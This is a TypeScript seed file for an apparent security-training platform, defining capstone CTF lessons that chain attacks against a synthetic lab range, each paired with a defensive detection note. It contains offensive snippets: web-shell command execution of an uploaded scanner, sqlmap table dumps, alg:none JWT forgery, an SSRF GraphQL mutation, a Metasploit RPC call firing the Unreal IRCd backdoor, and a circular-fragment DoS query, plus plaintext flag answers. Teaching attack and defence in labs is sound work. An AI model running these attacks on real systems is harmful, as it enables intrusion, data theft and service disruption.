import type { Atom, Chapter, Lesson } from "../types";

/* ════════════════════════════════════════════════════════════════════
   SEED — Path F · Cross-Language Red Team Capstone (PROJECT_PROMPT §4.6).
   Chained CTF engagements that combine Bash recon → Go tooling → GraphQL
   exploitation → C# scanner orchestration → Python RE against the
   segmented synthetic range. Every atom is ethics-gated and tier-unlocked
   (post-exploitation), and carries the mandatory defensive mirror.
   ════════════════════════════════════════════════════════════════════ */

export const capstoneChapters: Chapter[] = [
  { id: "rf-cap-c1", bookSlug: "rangeforge-capstone", number: 1, order: 1, title: "ACME Full Kill Chain", summary: "Bash recon → web shell → pivot → corporate DB exfiltration, end to end.", lessonIds: ["F1"] },
  { id: "rf-cap-c2", bookSlug: "rangeforge-capstone", number: 2, order: 2, title: "GraphQL Injection Gauntlet", summary: "DVGA SQLi → forged admin JWT → SSRF → CSWSH, chained.", lessonIds: ["F2"] },
  { id: "rf-cap-c3", bookSlug: "rangeforge-capstone", number: 3, order: 3, title: "Metasploit-RPC Pop", summary: "C# orchestration over MSGPACK RPC pops Metasploitable 2.", lessonIds: ["F3"] },
  { id: "rf-cap-c4", bookSlug: "rangeforge-capstone", number: 4, order: 4, title: "Reproduce a Disclosure", summary: "Reproduce a real GraphQL CVE against versioned unpatched/patched clones.", lessonIds: ["F4"] },
];

export const capstoneLessons: Lesson[] = [
  {
    id: "F1",
    chapterId: "rf-cap-c1",
    moduleCode: "F1",
    order: 1,
    title: "ACME Full Kill Chain",
    summary: "Chain Bash recon, a dropped web shell, a Go pivot scanner and a Bash exfil framework into one engagement against the segmented ACME range.",
    atomIds: ["f1-recon", "f1-pivot", "f1-flag"],
    beats: {
      concept: {
        heading: "Five tools, one kill chain",
        body: "The capstone is not a new technique — it's the discipline of chaining proven ones across a network boundary. You recon the public net, land on <span class=\"mono\">p-web-01</span>, then use the foothold to reach the non-routable corporate net <span class=\"mono\">10.1.0.0/24</span> that recon alone could never touch.",
      },
      manualDo: {
        heading: "Recon → foothold",
        body: "Inventory the public range, find the exposed repo on p-web-01, and drop a web shell. The web shell is your pivot point into the corporate segment.",
        block: { lang: "bash", code: "nmap -sV -oG recon/acme.gnmap 172.16.10.0/24\ncurl -s http://172.16.10.11/.git/HEAD   # confirm the foothold" },
      },
      automate: {
        heading: "Pivot with a Go scanner through the web shell",
        body: "Compile the Go worker-pool scanner, push it through the web shell, and run it from p-web-01 to map the corporate net the attacker box can't see directly.",
        block: { lang: "bash", label: "pivot.sh", code: "go build -ldflags \"-w -s\" -o scan ./scanner   # static, stripped\ncurl -F 'file=@scan' http://172.16.10.11/upload\ncurl -s 'http://172.16.10.11/uploads/shell.php?c=./scan%2010.1.0.0/24'" },
      },
      defend: {
        heading: "Where this chain breaks under detection",
        body: "Each link emits a signal: the recon sweep (connection-rate), the /.git/ probe (WAF), the binary upload to the web root (FIM/EDR), and the east-west scan from a DMZ host (network anomaly). A defender only needs to catch one.",
        callout: { kind: "defense", text: "Segment + monitor east-west traffic: a public-DMZ host initiating connections into the corporate /24 is the highest-signal alert in the whole chain." },
      },
    },
  },
  {
    id: "F2",
    chapterId: "rf-cap-c2",
    moduleCode: "F2",
    order: 1,
    title: "GraphQL Injection Gauntlet",
    summary: "Chain a filter-arg SQLi, a forged admin JWT, an SSRF via importPaste and a CSWSH against DVGA into a single privilege-escalation gauntlet.",
    atomIds: ["f2-sqli", "f2-jwt", "f2-flag"],
    beats: {
      concept: {
        heading: "Compose primitives into impact",
        body: "Individually, a blind SQLi and an <span class=\"mono\">alg:none</span> JWT are findings. Chained, the SQLi leaks the signing context, the forged JWT unlocks admin mutations, and the SSRF reaches the internal Netcat target — escalating from anonymous to internal-network access.",
      },
      manualDo: {
        heading: "SQLi → leak → forge",
        body: "Drive SQLmap through the DVGA filter argument to extract the user table, then forge an unsigned admin token.",
        block: { lang: "bash", code: "sqlmap -r dvga.req -p filter --batch --dump -T userdb\n# forge alg:none admin JWT, then replay the privileged me{} query" },
      },
      automate: {
        heading: "SSRF + CSWSH to the internal target",
        body: "With admin, abuse <span class=\"mono\">importPaste</span> for SSRF to the Netcat-simulated internal host, and stand up a CSWSH page that exfiltrates subscription data over the WebSocket.",
        block: { lang: "graphql", label: "ssrf.graphql", code: "mutation { importPaste(host:\"10.1.0.20\", port:6379, path:\"/\", scheme:\"http\") { result } }" },
      },
      defend: {
        heading: "Cut the chain at the schema",
        body: "Parameterize filter resolvers (kills the SQLi), verify JWT <span class=\"mono\">alg</span> against an allowlist (kills the forgery), and allowlist SSRF egress hosts (kills the pivot). Defense-in-depth means no single bypass is fatal.",
        callout: { kind: "defense", text: "Reject tokens whose header alg isn't in your signing allowlist, and never trust user-supplied host/scheme in a server-side fetch resolver." },
      },
    },
  },
  {
    id: "F3",
    chapterId: "rf-cap-c3",
    moduleCode: "F3",
    order: 1,
    title: "Metasploit-RPC Pop",
    summary: "Use the C# MetasploitManager over MSGPACK RPC to fire the Unreal IRCd backdoor at Metasploitable 2 and read a root shell — proving end-to-end orchestration.",
    atomIds: ["f3-rpc", "f3-pop", "f3-flag"],
    beats: {
      concept: {
        heading: "Automation is the deliverable",
        body: "The capstone proves you can drive an exploitation framework programmatically: authenticate to <span class=\"mono\">msfrpcd</span>, select <span class=\"mono\">unix/irc/unreal_ircd_3281_backdoor</span>, set RHOSTS, execute, and read the resulting session — all from C# with no msfconsole.",
      },
      manualDo: {
        heading: "Authenticate to the RPC daemon",
        body: "Connect MetasploitManager to msfrpcd with MSGPACK, grab an auth token, and confirm the module list.",
        block: { lang: "csharp", code: "var msf = new MetasploitManager(token: await session.Authenticate());\nawait msf.ModuleExecute(\"exploit\", \"unix/irc/unreal_ircd_3281_backdoor\", opts);" },
      },
      automate: {
        heading: "Fire and read the root shell",
        body: "Set RHOSTS to Metasploitable 2, execute, poll for the new session, and run <span class=\"mono\">id</span> through it to capture the flag.",
        block: { lang: "bash", code: "# session opened → write id into the Unreal IRCd shell\nuid=0(root) gid=0(root)   # flag: RF{msf_rpc_root}" },
      },
      defend: {
        heading: "Detecting framework-driven exploitation",
        body: "RPC-driven attacks still produce on-wire artifacts: the IRCd backdoor handshake, an unexpected root shell, and outbound from a server that should never initiate connections. EDR on process lineage (ircd → /bin/sh) catches the pop.",
        callout: { kind: "defense", text: "Alert on a network service daemon spawning an interactive shell — that parent→child lineage is the backdoor's signature regardless of how it was triggered." },
      },
    },
  },
  {
    id: "F4",
    chapterId: "rf-cap-c4",
    moduleCode: "F4",
    order: 1,
    title: "Reproduce a Disclosure",
    summary: "Reproduce a real GraphQL CVE (Agoo circular fragments, CVE-2022-30288) against versioned unpatched and patched clones, then confirm the fix.",
    atomIds: ["f4-repro", "f4-verify", "f4-flag"],
    beats: {
      concept: {
        heading: "Disclosure discipline",
        body: "The final capstone mirrors responsible-disclosure work: reproduce a published CVE on the unpatched clone, document the exact trigger, then prove the patched clone is no longer vulnerable. Payloads only ever touch the versioned lab clones — never a real vendor API.",
      },
      manualDo: {
        heading: "Reproduce on the unpatched clone",
        body: "Send the circular-fragment query that crashed Agoo and observe the resource spike on the surfaced monitor.",
        block: { lang: "graphql", label: "cve-2022-30288.graphql", code: "fragment A on Query { ...B }\nfragment B on Query { ...A }\nquery { ...A }" },
      },
      automate: {
        heading: "Verify the patch closes it",
        body: "Replay the same payload against the patched clone; the depth/fragment-cycle guard rejects it before execution. Capture both results as the disclosure evidence.",
        block: { lang: "bash", code: "./repro.sh unpatched   # CPU spike, recovers\n./repro.sh patched     # rejected: fragment cycle detected" },
      },
      defend: {
        heading: "The fix is the mitigation",
        body: "Cycle detection in fragment resolution plus a query-depth limit is the upstream patch — exactly the Path G defense for circular-query DoS. Reproducing a CVE responsibly is how you validate a vendor's fix.",
        callout: { kind: "defense", text: "Detect fragment cycles at parse time and cap query depth; the disclosed-CVE track foregrounds scope agreements and responsible disclosure — never send payloads at a real company API." },
      },
    },
  },
];

export const capstoneAtoms: Atom[] = [
  mkAtom({ id: "f1-recon", lessonId: "F1", book: "black-hat-bash", chapter: 4, kind: "technique", title: "Recon → foothold on p-web-01", exact: "nmap -sV -oG recon/acme.gnmap 172.16.10.0/24", explainer: "Establish the public-net inventory and confirm the exposed repo foothold before pivoting.", difficulty: "advanced", state: "available", xp: 80, mitigation: "Connection-rate IDS + WAF on bulk /.git/ catch this stage." }),
  mkAtom({ id: "f1-pivot", lessonId: "F1", book: "black-hat-go", chapter: 2, kind: "codeListing", title: "Pivot a Go scanner through the web shell", exact: "curl -s 'http://172.16.10.11/uploads/shell.php?c=./scan 10.1.0.0/24'", explainer: "Use the foothold to run a compiled Go scanner against the non-routable corporate net.", difficulty: "advanced", state: "available", xp: 130, mitigation: "Monitor east-west traffic: a DMZ host scanning the corporate /24 is the top signal.", tier: true }),
  mkAtom({ id: "f1-flag", lessonId: "F1", book: "rangeforge-capstone", chapter: 1, kind: "technique", title: "Exfiltrate the corporate DB flag", exact: "RF{acme_pivot_2_db}", explainer: "Capture the planted PII row from c-db-01 after pivoting, proving the full kill chain.", difficulty: "advanced", state: "locked", xp: 200, mitigation: "DLP + egress monitoring on the corporate segment.", tier: true, oracle: { mode: "flag", flagHash: "acme_pivot_2_db" } }),

  mkAtom({ id: "f2-sqli", lessonId: "F2", book: "black-hat-graphql", chapter: 8, kind: "toolInvocation", title: "SQLmap through the DVGA filter arg", exact: "sqlmap -r dvga.req -p filter --batch --dump -T userdb", explainer: "Extract the user table via the injectable GraphQL filter argument.", difficulty: "advanced", state: "available", xp: 110, mitigation: "Parameterize the filter resolver; SQLi dies at the query layer." }),
  mkAtom({ id: "f2-jwt", lessonId: "F2", book: "black-hat-graphql", chapter: 7, kind: "technique", title: "Forge an alg:none admin JWT", exact: "{\"alg\":\"none\"}.{\"role\":\"admin\"}.", explainer: "Forge an unsigned admin token to unlock privileged mutations.", difficulty: "advanced", state: "available", xp: 120, mitigation: "Verify alg against a signing allowlist; reject 'none'.", tier: true }),
  mkAtom({ id: "f2-flag", lessonId: "F2", book: "rangeforge-capstone", chapter: 2, kind: "technique", title: "Exfil internal data via SSRF/CSWSH", exact: "RF{dvga_gauntlet_pwn}", explainer: "Chain SSRF + CSWSH from the forged-admin context to reach the internal target and capture the flag.", difficulty: "advanced", state: "locked", xp: 200, mitigation: "SSRF host allowlist + WebSocket Origin checks.", tier: true, oracle: { mode: "flag", flagHash: "dvga_gauntlet_pwn" } }),

  mkAtom({ id: "f3-rpc", lessonId: "F3", book: "gray-hat-csharp", chapter: 11, kind: "codeListing", title: "Authenticate to msfrpcd from C#", exact: "await msf.ModuleExecute(\"exploit\", \"unix/irc/unreal_ircd_3281_backdoor\", opts)", explainer: "Drive Metasploit programmatically over MSGPACK RPC — no msfconsole.", difficulty: "advanced", state: "available", xp: 130, mitigation: "Restrict msfrpcd to localhost; monitor RPC auth.", tier: true }),
  mkAtom({ id: "f3-pop", lessonId: "F3", book: "gray-hat-csharp", chapter: 11, kind: "technique", title: "Pop Metasploitable 2 → root shell", exact: "id → uid=0(root)", explainer: "Fire the Unreal IRCd backdoor and read a root session.", difficulty: "advanced", state: "available", xp: 150, mitigation: "EDR on ircd spawning /bin/sh — backdoor lineage signature.", tier: true }),
  mkAtom({ id: "f3-flag", lessonId: "F3", book: "rangeforge-capstone", chapter: 3, kind: "technique", title: "Capture the root flag", exact: "RF{msf_rpc_root}", explainer: "Write the planted flag via the root shell to prove orchestrated exploitation.", difficulty: "advanced", state: "locked", xp: 200, mitigation: "Service-account shell spawn alerting.", tier: true, oracle: { mode: "flag", flagHash: "msf_rpc_root" } }),

  mkAtom({ id: "f4-repro", lessonId: "F4", book: "black-hat-graphql", chapter: 10, kind: "technique", title: "Reproduce circular-fragment DoS (CVE-2022-30288)", exact: "fragment A on Query { ...B } fragment B on Query { ...A } query { ...A }", explainer: "Trigger the Agoo circular-fragment crash on the unpatched clone, watching the resource monitor.", difficulty: "advanced", state: "available", xp: 120, mitigation: "Fragment-cycle detection at parse time; query-depth limit." }),
  mkAtom({ id: "f4-verify", lessonId: "F4", book: "black-hat-graphql", chapter: 10, kind: "concept", title: "Verify the patch closes it", exact: "./repro.sh patched → rejected", explainer: "Replay the payload on the patched clone to confirm the cycle guard rejects it.", difficulty: "advanced", state: "available", xp: 90, mitigation: "The patch IS the mitigation — cycle detection + depth cap." }),
  mkAtom({ id: "f4-flag", lessonId: "F4", book: "rangeforge-capstone", chapter: 4, kind: "technique", title: "Submit the disclosure evidence flag", exact: "RF{cve_repro_responsible}", explainer: "Capture both unpatched-crash and patched-reject evidence as the disclosure proof.", difficulty: "advanced", state: "locked", xp: 180, mitigation: "Responsible disclosure: scope agreements, never real vendor APIs.", tier: true, oracle: { mode: "flag", flagHash: "cve_repro_responsible" } }),
];

type MkAtomArgs = {
  id: string; lessonId: string; book: string; chapter: number; kind: Atom["kind"]; title: string;
  exact: string; explainer: string; difficulty: Atom["difficulty"]; state: Atom["state"]; xp: number;
  mitigation?: string; tier?: boolean; oracle?: Atom["oracleSpec"];
};

function mkAtom(a: MkAtomArgs): Atom {
  return {
    id: a.id,
    lessonId: a.lessonId,
    skillNodeId: "sn-capstone",
    kind: a.kind,
    title: a.title,
    sourceCitation: { bookSlug: a.book, chapter: a.chapter },
    exactArtifact: a.exact,
    oracleSpec: a.oracle ?? null,
    explainer: a.explainer,
    mitigationNote: a.mitigation ?? "Carries a required detection/mitigation note (Path G mirror).",
    ethicsGateFlag: true,
    tierUnlockFlag: a.tier ?? false,
    toolVerbatim: true,
    gradeOnly: a.oracle ? "deterministic" : "rubric_only",
    srsEligible: false,
    difficulty: a.difficulty,
    state: a.state,
    xp: a.xp,
  };
}
